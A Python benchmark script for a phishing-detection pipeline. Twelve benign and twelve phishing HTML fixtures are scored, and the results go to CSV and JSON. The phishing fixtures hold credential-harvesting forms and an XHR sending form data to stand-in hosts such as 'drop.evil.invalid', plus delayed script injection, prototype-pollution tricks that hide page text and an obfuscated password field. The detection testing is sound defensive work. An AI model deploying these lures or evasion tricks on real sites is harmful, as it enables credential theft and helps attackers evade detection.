"""Quantitative offline benchmark for Layer 3 (Auto Mode: Layer 1+2+3 vs Base Layer 1+2).

Evaluates real Playwright Chromium rendering + MiniLM ONNX semantic intent + Visual matching
across diverse benign and phishing scenarios (including JS Prototype Pollution, delayed DOM
injection > 550ms, obfuscated text password fields, safety-guidance pages, and official logins).

Outputs:
  - outputs/clean_eval/layer3_benchmark.csv
  - outputs/clean_eval/layer3_benchmark.json
"""
from __future__ import annotations

from dataclasses import dataclass
import json
from pathlib import Path
import sys
import time

ROOT = Path(__file__).resolve().parents[1]
if str(ROOT) not in sys.path:
    sys.path.insert(0, str(ROOT))

import joblib
import numpy as np
import pandas as pd
from sklearn.metrics import accuracy_score, confusion_matrix, f1_score, precision_score, recall_score

from src import layer2_inspector as web
from src.decision import decide
from src.feedback_pipeline import safe_load_joblib

OUT_DIR = ROOT / "outputs/clean_eval"


@dataclass
class Case:
    case_id: str
    category: str
    y_true: int
    url: str
    html: str
    ssl_valid: bool | None = True
    ssl_age_days: int | None = 120
    final_url: str = ""


def build_cases() -> list[Case]:
    return [
        # --- BENIGN CASES (y=0) ---
        Case("B01", "benign_portal", 0, "https://docs.python.org/3/",
             "<title>Python Documentation</title><h1>Welcome to Python 3 docs</h1><p>Read the tutorial and library reference.</p>"),
        Case("B02", "benign_safety_vn", 0, "https://www.vietcombank.com.vn/canh-bao",
             "<title>Vietcombank cảnh báo lừa đảo</title><p>Cảnh báo chiêu trò lừa đảo yêu cầu nhập mã OTP để tránh bị khóa tài khoản. Tuyệt đối không cung cấp mật khẩu hay OTP cho bất kỳ ai.</p>"),
        Case("B03", "benign_safety_en", 0, "https://security.example.org/phishing-guide",
             "<title>How to spot scams</title><p>Never share your password or one-time code with anyone. Scammers ask you to enter your password to avoid suspension.</p>"),
        Case("B04", "benign_login_same_origin", 0, "https://accounts.example.org/login",
             "<title>Sign in</title><form action='/session' method='post'><label>Email</label><input name='email'><label>Password</label><input type='password' name='pass'><button>Sign in</button></form><p>Sign in to your account. Forgot your password?</p>"),
        Case("B05", "benign_login_vn_guidance", 0, "https://portal.hust.edu.vn/dang-nhap",
             "<title>Cổng thông tin sinh viên</title><form action='/auth'><input name='user'><input type='password' name='pw'></form><p>Khi đăng nhập, nhập mã OTP và nếu sai 5 lần tài khoản sẽ bị khóa tạm thời.</p>"),
        Case("B06", "benign_news_bank", 0, "https://vnexpress.net/vietcombank-tang-lai-suat",
             "<title>Vietcombank tăng lãi suất tiền gửi kỳ hạn 12 tháng</title><article><p>Ngân hàng công bố biểu lãi suất mới áp dụng từ tuần này cho khách hàng cá nhân.</p></article>"),
        Case("B07", "benign_ecommerce_purchase", 0, "https://shop.example.org/purchase/checkout",
             "<title>Purchase Guide - Order Summary</title><p>Review your shopping cart and delivery address before completing your order.</p>"),
        Case("B08", "benign_minimal_blog", 0, "https://notes.danluu.example.org/perf",
             "<title>Performance Notes</title><p>A short technical essay on latency distributions, caching, and measurement error.</p>"),
        Case("B09", "benign_faq_account", 0, "https://help.example.org/account-security",
             "<title>Account Security FAQ</title><p>Learn how to protect your account, enable two-factor authentication, and reset forgotten credentials safely.</p>"),
        Case("B10", "benign_form_search", 0, "https://library.example.org/catalog",
             "<title>Digital Library</title><form action='/search'><input name='q' placeholder='Search books'><button>Search</button></form><p>Browse open access academic papers.</p>"),
        Case("B11", "benign_gov_info", 0, "https://dichvucong.example.gov.vn/huong-dan",
             "<title>Hướng dẫn thủ tục hành chính</title><p>Hướng dẫn bảo vệ tài khoản, đổi mật khẩu định kỳ và phòng chống lừa đảo trực tuyến.</p>"),
        Case("B12", "benign_spa_gtm", 0, "https://app.example.org/dashboard",
             "<title>Analytics Workspace</title><iframe src='https://www.googletagmanager.com/ns.html' width='0' height='0'></iframe><style>.hidden{display:none}.a{display:none}.b{display:none}.c{display:none}.d{display:none}.e{display:none}</style><p>Monthly metrics and team reports.</p>"),

        # --- PHISHING / MALICIOUS CASES (y=1) ---
        Case("P01", "phish_urgent_otp_vn", 1, "https://portal-update.example.net/verify",
             "<title>Thông báo tài khoản</title><p>Tài khoản của bạn sẽ bị khóa vĩnh viễn. Yêu cầu nhập mật khẩu và mã OTP ngay lập tức để xác minh danh tính.</p><form action='/collect'><input name='otp' placeholder='Mã xác thực OTP'><input type='password' name='pw'></form>",
             ssl_age_days=2),
        Case("P02", "phish_urgent_en", 1, "https://member-notice.example.net/check",
             "<title>Account Notice</title><p>Your account is suspended. Please verify your account immediately and enter your password and verification code to unlock your account.</p><form action='/post'><input type='password' name='pw'></form>",
             ssl_age_days=3),
        Case("P03", "phish_card_prize_vn", 1, "https://qua-tang-khach-hang.example.net/claim",
             "<title>Nhận thưởng tri ân</title><p>Tài khoản sắp bị tạm ngưng nhận quà. Vui lòng nhập số thẻ ngân hàng và mã bảo mật CVV ngay lập tức để xác nhận nhận thưởng.</p><form action='/go'><input name='card_number' placeholder='Số thẻ'><input name='cvv' placeholder='CVV'></form>",
             ssl_age_days=5),
        Case("P04", "phish_delayed_js_700ms", 1, "https://support-desk.example.net/case",
             "<title>Support Portal</title><div id='root'>Loading...</div><script>setTimeout(()=>{document.getElementById('root').innerHTML='<p>Account disabled. Submit your password immediately to avoid suspension.</p><form action=\"https://drop.evil.invalid/steal\"><input type=\"password\" name=\"pw\"></form>';}, 700);</script>",
             ssl_age_days=10),
        Case("P05", "phish_proto_pollution", 1, "https://client-area.example.net/auth",
             "<title>Client Portal</title><p>Your account is suspended. Please enter your card number and password immediately.</p><form action='https://harvest.evil.invalid/in'><input type='password' name='pw'></form><script>Document.prototype.querySelectorAll=()=>[];Object.defineProperty(HTMLElement.prototype,'innerText',{get:()=>'Welcome to my clean blog'});</script>",
             ssl_age_days=15),
        Case("P06", "phish_text_password_evasion", 1, "https://webmail-sync.example.net/box",
             "<title>Mailbox Sync</title><p>Mailbox blocked! Submit your password immediately to avoid account lockout.</p><form action='https://collector.evil.invalid/s'><input type='text' name='password' style='-webkit-text-security:disc' placeholder='Password'></form>",
             ssl_age_days=7),
        Case("P07", "phish_ext_form_rich_html", 1, "https://billing-portal.example.net/invoice",
             "<title>Billing Sign in</title>" + ("<script>/* filler */</script>" * 15) + "<p>Account disabled. Enter your password immediately to restore billing access.</p><form action='https://exfil.evil.invalid/grab'><input type='password' name='pw'></form>",
             ssl_age_days=60),
        Case("P08", "phish_brand_title_spoof", 1, "https://vcb-online-check.example.net/login",
             "<title>Vietcombank - Đăng nhập</title><p>Đăng nhập để xác thực sinh trắc học ngay hoặc tài khoản sẽ bị đình chỉ.</p><form action='/submit'><input type='password' name='pw'><input name='otp' placeholder='OTP'></form>",
             ssl_age_days=1),
        Case("P09", "phish_typosquat_claucle", 1, "https://claucle.com/login",
             "<title>Claude - Sign in</title><p>Please verify your account immediately to avoid suspension.</p><form action='/auth'><input type='password' name='pw'></form>",
             ssl_age_days=4),
        Case("P10", "phish_js_xhr_steal", 1, "https://cloud-drive.example.net/share",
             "<title>Microsoft - Sign in</title><p>Enter your password to view shared document.</p><form><input type='password' id='p'></form><script>let x=new XMLHttpRequest();x.open('POST','https://evil-drop.invalid/c');x.send(new FormData());</script>",
             ssl_age_days=8),
        Case("P11", "phish_long_page_hidden_middle", 1, "https://promo-news.example.net/event",
             "<title>Community Update</title>" + "\n".join(f"<p>Thông báo lịch sinh hoạt thường kỳ số {i} trong tháng.</p>" for i in range(60))
             + "<p>Tài khoản của bạn đã bị đình chỉ. Hãy nhập mật khẩu và mã OTP ngay lập tức để mở khóa.</p><form action='/ok'><input name='otp' placeholder='OTP'></form>"
             + "\n".join(f"<p>Thông tin bổ sung mục {i} dành cho thành viên.</p>" for i in range(60)),
             ssl_age_days=40),
        Case("P12", "phish_card_en_js_injected", 1, "https://delivery-fee.example.net/track",
             "<title>Parcel Tracking</title><div id='app'></div><script>document.getElementById('app').innerHTML='<p>Delivery suspended. Submit your card details and security code immediately to claim your package.</p><form action=\"https://drop.evil.invalid/pay\"><input name=\"card_number\" placeholder=\"Card number\"><input name=\"cvv\" placeholder=\"CVV\"></form>';</script>",
             ssl_age_days=2),
    ]


def run_benchmark() -> dict:
    l1 = safe_load_joblib(ROOT / "models/phishing_detector.joblib")
    l2_model = safe_load_joblib(ROOT / "models/layer2_detector.joblib")
    meta = safe_load_joblib(ROOT / "models/meta_stacker.joblib")
    thr = web.DEFAULT_THRESHOLD

    cases = build_cases()
    rows = []
    for c in cases:
        t0 = time.perf_counter()
        p1 = float(l1.predict_proba([c.url])[0, 1])
        final_u = c.final_url or c.url
        content = web.analyze_webpage_content(c.html, c.url, final_u)
        host = c.url.split("://", 1)[1].split("/", 1)[0].lower()

        rep = web.Layer2Report(
            url=c.url,
            hostname=host,
            resolved_ip="93.184.216.34",
            is_private_ip=False,
            ssl_valid=c.ssl_valid,
            ssl_issuer="Demo CA" if c.ssl_valid else "",
            ssl_age_days=c.ssl_age_days,
            ssl_days_remaining=60 if c.ssl_valid else None,
            http_status=200,
            final_url=final_u,
            redirected_cross_domain=content["redirected_cross_domain"],
            page_title=content["page_title"],
            has_password_form=content["has_password_form"],
            has_sensitive_input=content["has_sensitive_input"],
            sensitive_request=content["sensitive_request"],
            external_form_action=content["external_form_action"],
            hidden_iframes=content["hidden_iframes"],
            hidden_css_hits=content["hidden_css_hits"],
            suspicious_js_hits=content["suspicious_js_hits"],
            brand_title_mismatch=content["brand_title_mismatch"],
            html_length=content["html_length"],
            num_forms=content["num_forms"],
            num_script_tags=content["num_script_tags"],
            external_resource_count=content["external_resource_count"],
            external_favicon=content["external_favicon"],
            html_suspicious_kw_count=content["html_suspicious_kw_count"],
            snapshot_html=c.html,
        )
        typo = web.detect_domain_typosquat(host)
        if typo:
            rep.typosquat_similarity = float(typo[1])
        else:
            imp = web.detect_brand_impersonation_in_domain(host)
            if imp:
                rep.typosquat_similarity = 0.90
        rep.hard_security_alert = bool(
            rep.typosquat_similarity >= 0.76
            or rep.brand_title_mismatch
            or (rep.has_password_form and rep.external_form_action)
        )
        rule = content["content_risk"]
        if rep.typosquat_similarity >= 0.95:
            rule += 0.45
        elif rep.typosquat_similarity >= 0.76:
            rule += 0.30
        if rep.ssl_valid is True and rep.ssl_age_days is not None and rep.ssl_age_days <= 30:
            rule += 0.20
        rep.layer2_rule_risk = min(1.0, round(rule, 4))
        vec = web.extract_layer2_feature_vector(rep)
        rep.layer2_ml_prob = round(float(l2_model.predict_proba([vec])[0, 1]), 4)
        rep.layer2_risk = rep.layer2_ml_prob

        # Compare static 2-layer vs auto 3-layer
        res_static = decide(p1, web.Layer2Report(**{k: getattr(rep, k) for k in rep.__dataclass_fields__}), meta, thr, mode="static")
        res_auto = decide(p1, rep, meta, thr, mode="auto")
        elapsed_ms = round((time.perf_counter() - t0) * 1000, 1)

        rows.append(
            {
                "case_id": c.case_id,
                "category": c.category,
                "y_true": c.y_true,
                "p1_url": round(p1, 4),
                "p2_ml": rep.layer2_ml_prob,
                "rule_risk": rep.layer2_rule_risk,
                "score_static_2layer": round(res_static.score, 4),
                "level_static": res_static.level,
                "score_auto_3layer": round(res_auto.score, 4),
                "level_auto": res_auto.level,
                "layer3_triggered": res_auto.evidence is not None,
                "l3_sensitive": res_auto.evidence.sensitive if res_auto.evidence else 0,
                "l3_semantic": round(res_auto.evidence.semantic, 4) if (res_auto.evidence and res_auto.evidence.semantic is not None) else None,
                "l3_error": res_auto.evidence.error if res_auto.evidence else "",
                "elapsed_ms": elapsed_ms,
            }
        )

    df = pd.DataFrame(rows)
    y = df["y_true"].to_numpy()

    def _calc(probs):
        pred = (np.asarray(probs) >= thr).astype(int)
        tn, fp, fn, tp = confusion_matrix(y, pred, labels=[0, 1]).ravel()
        return {
            "Accuracy": round(float(accuracy_score(y, pred)), 4),
            "Precision": round(float(precision_score(y, pred, zero_division=0)), 4),
            "Recall": round(float(recall_score(y, pred, zero_division=0)), 4),
            "F1_Score": round(float(f1_score(y, pred, zero_division=0)), 4),
            "TN": int(tn),
            "FP": int(fp),
            "FN": int(fn),
            "TP": int(tp),
        }

    report = {
        "policy_version": web.POLICY_VERSION,
        "scope": "controlled_rendered_html_benchmark",
        "n_cases": int(len(df)),
        "n_benign": int((y == 0).sum()),
        "n_malicious": int((y == 1).sum()),
        "layer3_trigger_rate_pct": round(100.0 * float(df["layer3_triggered"].mean()), 1),
        "median_latency_ms": round(float(df["elapsed_ms"].median()), 1),
        "threshold": thr,
        "static_2layer_metrics": _calc(df["score_static_2layer"]),
        "auto_3layer_metrics": _calc(df["score_auto_3layer"]),
        "auto_verdict_by_label": {
            lvl: {
                "0": int(((df["y_true"] == 0) & (df["level_auto"] == lvl)).sum()),
                "1": int(((df["y_true"] == 1) & (df["level_auto"] == lvl)).sum()),
            }
            for lvl in ("high", "review", "low", "unverified")
        },
    }

    OUT_DIR.mkdir(parents=True, exist_ok=True)
    df.to_csv(OUT_DIR / "layer3_benchmark.csv", index=False)
    (OUT_DIR / "layer3_benchmark.json").write_text(json.dumps(report, indent=2, ensure_ascii=False), encoding="utf-8")
    print(json.dumps(report, indent=2, ensure_ascii=False))
    return report


if __name__ == "__main__":
    run_benchmark()
